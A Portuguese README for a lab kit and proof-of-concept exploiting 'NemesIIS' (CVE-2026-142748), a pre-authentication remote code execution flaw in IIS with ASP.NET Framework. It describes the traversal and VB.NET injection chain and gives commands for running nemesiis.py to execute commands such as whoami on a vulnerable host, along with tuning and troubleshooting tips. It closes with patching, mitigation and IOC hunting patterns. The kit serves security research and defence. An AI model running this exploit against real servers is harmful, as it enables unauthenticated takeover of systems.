# NemesIIS (CVE-2026-142748) — kit de laboratório

> Lab reprodutível e PoC para o **RCE pré-autenticação** do IIS + ASP.NET
> Framework (CVE-2026-142748): um único `GET` encadeia traversal legado,
> confusão path/query e injeção no compilador VB.NET. Só para lab isolado.

<div align="center">

[![CVE-2026-142748](https://img.shields.io/badge/CVE-2026--142748-red)](https://nvd.nist.gov/vuln/detail/CVE-2026-142748)
![Impacto](https://img.shields.io/badge/impacto-pre--auth%20RCE-critical)
![Plataforma](https://img.shields.io/badge/alvo-IIS%20%2B%20ASP.NET%20Framework-5C2D91)
![Python](https://img.shields.io/badge/python-3.x-3776AB?logo=python&logoColor=white)
![CWE](https://img.shields.io/badge/CWE--22%20%7C%20CWE--94-path%20traversal%20%2B%20code%20injection-orange)
[![License: MIT](https://img.shields.io/badge/license-MIT-green)](LICENSE)
![Escopo](https://img.shields.io/badge/escopo-lab%20only-yellow)

</div>

PoC para reproduzir, em um lab isolado, o RCE pré-autenticação do IIS +
ASP.NET Framework corrigido pela Microsoft em **08/12/2026**.

> **Use somente em VMs/sistemas que você possui ou tem autorização escrita.**
> O kit foi desenhado para um lab offline (Kali → Windows). Não exponha a VM na
> Internet e não aponte o PoC para alvos de terceiros.

**Kit, PoC, banner e demo por [eduxcode](https://github.com/eduxcode).**

<div align="center">
  <img src="docs/img/cover.png" alt="Terminal NemesIIS: banner CVE-2026-142748 e etapas LIVE, CHECK, WHOAMI e HOST do demo.sh contra o lab" width="880">
</div>

---

## 1. O que a falha é (versão curta)

- **CVE:** CVE-2026-142748 (“NemesIIS”)
- **Componente:** .NET Framework / ASP.NET (não é o ASP.NET Core)
- **Tipo:** RCE pré-autenticação, um único GET
- **Alvo:** IIS com ASP.NET Framework e `targetFramework` < 4.6.2
  (path handling legado ativo). Em builds anteriores ao 25H2, o site padrão do
  IIS já basta; não precisa de aplicação customizada. No Windows 11 25H2 o
  carrier stock do WinSxS não compila sozinho, então o lab cria um `.aspx`
  mínimo (detalhe na seção 3.1).
- **Impacto:** código roda com a identidade do app pool
  (normalmente `IIS APPPOOL\DefaultAppPool`), não como SYSTEM.
- **Correção:** atualizações .NET Framework de 08/12/2026.
  Builds corrigidas de `System.Web.dll`: `4.8.9366.0` (4.8.1),
  `4.8.4813.0` (4.8), `4.7.4152.0` (4.7).

A cadeia tem três “gadgets”:

1. **Traversal legado:** `...` vira `..` no `LegacyNormalizePath`; caminhos
   acima de 259 caracteres caem na checagem manual, que só procura `\..\`.
2. **Confusão path/query:** o filtro cookieless `/(X(A))/` não recua o
   ponteiro `savedQuery` junto com o backup; `?` depois de `..` faz parte da
   query virar path.
3. **Injeção no compilador VB.NET:** o `#ExternalSource("arquivo")` não escapa
   aspas curvas (`“ ”`) nem U+2028; o nome do arquivo injeta código VB. O
   código cai em `Shared Sub New`, que roda antes da exceção de `PathInfo`.

O “carrier” é um `.aspx` que o ASP.NET aceita compilar depois do traversal. No
writeup original é o `default.aspx` do ASP.NET Web Administration Tool dentro do
`C:\Windows\WinSxS\*aspnet_webadmin*`, um arquivo DCS comprimido que compila
como VB.NET. No **Windows 11 25H2** esse arquivo é texto e depende de master
pages/recursos, então ele não compila sozinho; o kit cria um carrier mínimo em
`C:\poc\carrier.aspx` (fora do webroot) para o lab. A falha explorada é a mesma:
o ASP.NET compila o arquivo alcançado pelo traversal e usa o caminho injetado no
`#ExternalSource`.

---

## 2. Topologia do lab

```
+-----------------------------+          +----------------------------------+
| Kali VM                     |  HTTP    | Windows 11 VM                    |
| 192.168.56.10               | -------> | 192.168.56.20                    |
|                             |  :80     | IIS + ASP.NET 4.8.1              |
| python3 nemesiis.py         |          | Default Web Site (C:\inetpub)    |
+-----------------------------+          +----------------------------------+
        Host-only / Bridged (as duas VMs precisam se ver)
```

Requisitos:

- Windows 11 **Pro, Enterprise ou Education** (o Home não traz IIS). Se tiver
  só o Home, use uma VM Windows Server 2022/2025 de avaliação.
- IIS com ASP.NET 4.x (o `setup_windows.ps1` instala).
- Kali com Python 3 (sem bibliotecas extras).
- As duas VMs na mesma rede host-only/bridged.

Recomendações:

- Use **Host-only** (VirtualBox) ou **Host-only / vmnet** (VMware) para as duas
  VMs. NAT separado costuma impedir o Kali de alcançar o Windows.
- Tire um **snapshot limpo** da VM Windows antes de instalar qualquer update.
- Se possível, instale o Windows a partir de uma ISO anterior a dezembro/2026 e
  **não** deixe o Windows Update rodar antes de preparar o alvo.

---

## 3. Preparar o Windows (alvo)

Dentro da VM Windows, abra o **PowerShell como Administrador** e rode:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force
cd <pasta-onde-voce-copiou-o-kit>
.\setup_windows.ps1
```

> Copie o `setup_windows.ps1` para o Windows por pasta compartilhada, clipboard
> ou `scp`. O PoC (`nemesiis.py`) fica no Kali.

O script:

- instala IIS + ASP.NET 4.x (`IIS-ASPNET45`, `IIS-NetFxExtensibility45`,
  `IIS-ISAPIExtensions`, `IIS-ISAPIFilter`);
- sobe o `Default Web Site` e libera TCP 80 no firewall;
- cria o carrier mínimo `C:\poc\carrier.aspx` (fora do webroot);
- mostra o IP da VM;
- enumera `C:\Windows\WinSxS\*aspnet_webadmin*` (variante `--stock`);
- mostra a versão de `System.Web.dll` e diz se o patch de 08/12/2026 entrou.

### 3.1 Conferência manual

```powershell
# O site está de pé?
Invoke-WebRequest http://localhost/ -UseBasicParsing | Select-Object StatusCode

# Qual é o WinSxS real? (varia por build/arquitetura)
Get-ChildItem C:\Windows\WinSxS -Directory -Filter "*aspnet_webadmin*" |
    Select-Object -ExpandProperty Name

# Versão do System.Web.dll
(Get-Item C:\Windows\Microsoft.NET\Framework64\v4.0.30319\System.Web.dll).VersionInfo.FileVersion

# Carrier do lab (precisa existir)
Test-Path C:\poc\carrier.aspx
Get-Content C:\poc\carrier.aspx
```

O carrier é só isto:

```aspx
<%@ Page Language="VB" %>
<!DOCTYPE html>
<html><body>NemesIIS carrier</body></html>
```

Ele fica **fora** do webroot (`C:\poc`) justamente para mostrar o ponto central
da falha: o ASP.NET compila um `.aspx` que não está sob `C:\inetpub\wwwroot`,
alcançado pelo traversal com `...`. No Windows 11 25H2 o `default.aspx` stock do
WinSxS é texto e tem dependências (`WebAdminNoButtonRow.master`,
`App_LocalResources`, etc.), então ele não serve como carrier; em builds antigas
ele era DCS e compilava sozinho.

Se o script mostrar **“patch INSTALADO”**, o alvo vai responder `400 Bad Request`.
Para reproduzir o “antes”, use um snapshot/VM sem a atualização cumulativa de
dezembro/2026. O `400` serve como prova de “depois do patch”.

### 3.2 Não crie `web.config` com `targetFramework` novo

O site padrão não tem `web.config`; é justamente isso que mantém o path handling
legado. Se você adicionar `<httpRuntime targetFramework="4.8" />`, o alvo deixa
de ser vulnerável (útil para demonstrar mitigação, ruim para o “antes”).

Durante os testes pode aparecer um `web.config` mínimo só com
`<customErrors mode="Off" />` (por exemplo, se você rodou `appcmd`). Ele **não**
afeta a exploração e não precisa existir. Para deixar o alvo idêntico ao site
padrão, apague como administrador na VM:

```powershell
Remove-Item C:\inetpub\wwwroot\web.config -ErrorAction SilentlyContinue
Remove-Item C:\inetpub\wwwroot\navigationBar.ascx -ErrorAction SilentlyContinue
```

---

## 4. Preparar o Kali (atacante)

O PoC usa **somente a biblioteca padrão do Python 3** (socket cru). Não precisa
instalar `requests`, `pwntools` etc.

```bash
cd /home/kali/pentest/nemesiis
chmod +x demo.sh
python3 --version
```

Teste a conectividade:

```bash
ping -c 2 192.168.56.20
curl -I http://192.168.56.20/
```

O `curl` deve mostrar `HTTP/1.1 200 OK` e `Server: Microsoft-IIS/10.0`.

> **Rede:** nesta Kali a interface principal está em `10.0.2.15` (NAT). Se a VM
> Windows também estiver em NAT, uma não enxerga a outra. Coloque as duas em
> **host-only** ou **bridged** (no VirtualBox/VMware) antes de testar.

> **Por que socket cru?** `requests`/`urllib3` normalizam `\` e `/..`, e isso
> quebra o Gadget B. O PoC envia os bytes exatos.

---

## 5. Rodar o PoC

### 5.1 Verificação (não executa comando)

```bash
python3 nemesiis.py --target http://192.168.56.20 --check
```

Saída esperada quando vulnerável (o banner de créditos aparece em toda execução;
use `--no-banner` para omitir em scripts):

```
 _   _ _____ __  __ _____ ____ ___ ___ ____
| \ | | ____|  \/  | ____/ ___|_ _|_ _/ ___|
|  \| |  _| | |\/| |  _| \___ \| | | |\___ \
| |\  | |___| |  | | |___ ___) | | | | ___) |
|_| \_|_____|_|  |_|_____|____/___|___|____/
  CVE-2026-142748  |  PoC por eduxcode
  https://github.com/eduxcode
  Lab isolado. Use apenas em sistemas autorizados.

[*] alvo    : http://192.168.56.20:80
[*] modo    : check
[*] carrier : poc/carrier.aspx
[*] geometria: trav=4 s=32 backtracks=14
[*] [1/1] poc/carrier.aspx  seg=245/255 bytes
[+] HTTP/1.1 200 OK
[+] VULNERAVEL: NEMESIIS-RCE:DESKTOP-XXXX
[+] VULNERAVEL: header X-NemesIIS: 1a2b3c4d
```

O `nome-do-host` vem de `System.Environment.MachineName`; o header é um nonce
aleatório. Se você repetir com o mesmo nonce/caminho, pode receber `500` porque
`Shared Sub New` roda uma vez por compilação. O script sorteia um padding novo
a cada tentativa.

### 5.2 Executar comando

Por padrão o comando vai no header `X-Cmd` (sem limite de tamanho e com barras):

```bash
python3 nemesiis.py --target http://192.168.56.20 --cmd "whoami"
python3 nemesiis.py --target http://192.168.56.20 --cmd "cmd /c hostname & ver"
python3 nemesiis.py --target http://192.168.56.20 --cmd "cmd /c whoami /priv"
python3 nemesiis.py --target http://192.168.56.20 --cmd "cmd /c dir C:\\inetpub\\wwwroot"
```

Saída esperada:

```
[+] HTTP/1.1 200 OK
[+] ---------------- stdout ----------------
iis apppool\defaultapppool
[+] -----------------------------------------
```

### 5.3 Carrier e geometria (se precisar ajustar)

O padrão do kit é `--carrier poc/carrier.aspx` com
`--traversals 4` e `--s-count 32` (`s = 4 × traversals + 16`). Essa geometria
foi verificada no Windows 11 25H2 e é a que deixa o path dentro da janela do
branch legado sem estourar o limite de URL.

Se você trocar o carrier (por exemplo, para o `default.aspx` stock do WinSxS),
o offset muda. Para a variante stock:

```bash
python3 nemesiis.py --target http://192.168.56.20 --check --stock
# ou fixe o diretório:
python3 nemesiis.py --target http://192.168.56.20 --check \
  --winsxs amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75
```

No 25H2 o `default.aspx` stock não compila (dependências de master/resources),
então a variante que funciona no lab é o carrier `C:\poc\carrier.aspx`.

Ajustes manuais:

```bash
# outra geometria (trav=3 -> s=28, trav=5 -> s=36, ...)
python3 nemesiis.py --target http://192.168.56.20 --check --traversals 5 --s-count 36

# carrier em outro caminho, relativo à raiz do drive
python3 nemesiis.py --target http://192.168.56.20 --check --carrier "poc/outro.aspx"
```

A regra empírica do lab: `s_count = 4 * traversals + 16` (dois valores
funcionam: `+16` e `+18`). Para o carrier stock do WinSxS o offset sobe para
`+24`/`+26`.

### 5.4 Ver a requisição crua (para Burp Repeater)

```bash
python3 nemesiis.py --target http://192.168.56.20 --check --dry-run
```

Copie a linha `GET ... HTTP/1.1` + headers para o Burp Repeater. O Burp manda os
bytes como estão. Não use “Normalize path”.

### 5.5 Demo guiada (com pausas)

```bash
./demo.sh http://192.168.56.20
# ou, se quiser a variante stock do writeup:
WINSXS=amd64_netfx4-... ./demo.sh http://192.168.56.20
```

---

## 6. Troubleshooting

| Sintoma | Causa provável | O que fazer |
|---|---|---|
| `400 Bad Request` seco (11 bytes) | Build **corrigida** | Confira `System.Web.dll`; use snapshot sem o patch para o “antes”. |
| `400` com `maxUrlLength` | ASP.NET recusou pelo tamanho antes de compilar | Reduza `--s-count`/`--traversals`; use o site padrão sem `web.config`. |
| `404` em todos os candidatos | Carrier não existe ou geometria errada | `Test-Path C:\poc\carrier.aspx`; rode o `setup_windows.ps1`; ajuste `--s-count`. |
| `500 Cannot use a leading ..` | Geometria fora da janela | Tente `--s-count 34` (ou `s = 4*trav + 18`) e confira `--traversals`. |
| `500 The resource object ... PageTitle` | Carrier stock do WinSxS no 25H2 (texto com dependências) | Use o carrier do lab (`--carrier poc/carrier.aspx`, padrão). |
| `500 BC30035 Syntax error` | Bug de sintaxe no VB injetado (ex.: `&O` é literal octal) | Use a versão atual do kit; não troque `&w` por `&o`. |
| `500` depois de ~0,5 s | A página compilou como C# (`defaultLanguage="c#"`) | O site padrão não tem isso; remova `defaultLanguage` do `web.config` do lab. |
| `403` em três seguidos | Request Filtering / URLScan / WAF | Lab: desative filtro/URLScan temporariamente. |
| `500` na segunda tentativa | `.cctor` roda uma vez por compilação | O script já randomiza o path; não reutilize o mesmo nonce/uniq. |
| Timeout / conexão recusada | NAT das VMs ou firewall | Use host-only/bridged; libere TCP 80; teste `curl` do Kali. |
| `CreateObject` falhou | Política bloqueia WScript.Shell | Use outro vetor no lab ou apenas o modo `--check`. |
| Corpo vazio no exec | Comando sem stdout ou `Response.Write` não flushou | Use `--check` para confirmar; teste `cmd /c echo teste`. |

---

## 7. Detecção e mitigação

### Correção

1. Aplique as atualizações .NET Framework de **08/12/2026** (Windows Update /
   catálogo da Microsoft). Reinicie.
2. Confirme a versão de `System.Web.dll`:
   - 4.8.1 → `4.8.9366.0` ou maior
   - 4.8 → `4.8.4813.0` ou maior
   - 4.7 → `4.7.4152.0` ou maior
3. Se não puder atualizar já: suba `httpRuntime targetFramework` para
   **≥ 4.6.2** (desliga o path handling legado). `Switch.System.IO.UseLegacyPathHandling=false`
   só funciona se o app realmente targetar a versão nova; testar.
4. IIS em pipeline **Classic** não foi explorável no lab, mas não é correção.
5. `sessionState cookieless="UseCookies"` **não** corrige (o filtro continua ativo).
6. WAF/Cloudflare/Akamai tiveram proteção temporária; não substitui o patch.

### IOC / hunting

Procure em uma mesma URL:

- `/(X(` ou `/(S(` (cookieless)
- `...` repetido (`/.../.../...`)
- `%E2%80%9D` (aspas curvas) e `%E2%80%A8` (U+2028)
- `WinSxS` e `aspnet_webadmin`
- `default.aspx/` seguido de padding e `..?\..`

Nos logs do IIS, o campo `cs-uri-stem`/`cs-uri-query` pode aparecer decodificado
ou truncado; correlacione com `400`, `404` e `500` no mesmo período e com
requisições para `aspnet_webadmin`. Preserve os logs antes de aplicar o patch.

### Referências

- Searchlight Cyber — writeup técnico:
  <https://www.slcyber.io/research/nemesiis-writeup>
- Microsoft — advisory CVE-2026-142748:
  <https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-142748>
- Cyber Security News — exploração in-the-wild:
  <https://cybersecuritynews.com/nemesiis-microsoft-iis-rce/>
- PoCs públicos usados como base:
  - <https://github.com/dinosn/CVE-2026-142748>
  - <https://github.com/stevenyu113228/nemesiis-cve-2026-142748>

---

## 8. Arquivos do kit

| Arquivo | Para quê |
|---|---|
| `nemesiis.py` | PoC unificado: `--check` (marcador) e `--cmd` (executa e reflete stdout). |
| `setup_windows.ps1` | Prepara IIS/ASP.NET, firewall, cria o carrier do lab e checa o patch. |
| `demo.sh` | Demo guiada: executa `--check` e `--cmd` em sequência, com pausas. |
| `README.md` | Este guia (pesquisa, lab e uso do PoC). |
| `poc_dinosn.py`, `poc_rce.py` | PoCs públicos originais, mantidos para referência. |

---

## 9. Aviso

Este material é educacional e foi escrito para um laboratório isolado. A
exploração de sistemas sem autorização é crime na maioria das jurisdições
(incluindo o Brasil, Lei 12.737/2012). Use apenas em VMs suas, com snapshot e
rede isolada. A falha já foi corrigida pela Microsoft em 08/12/2026.
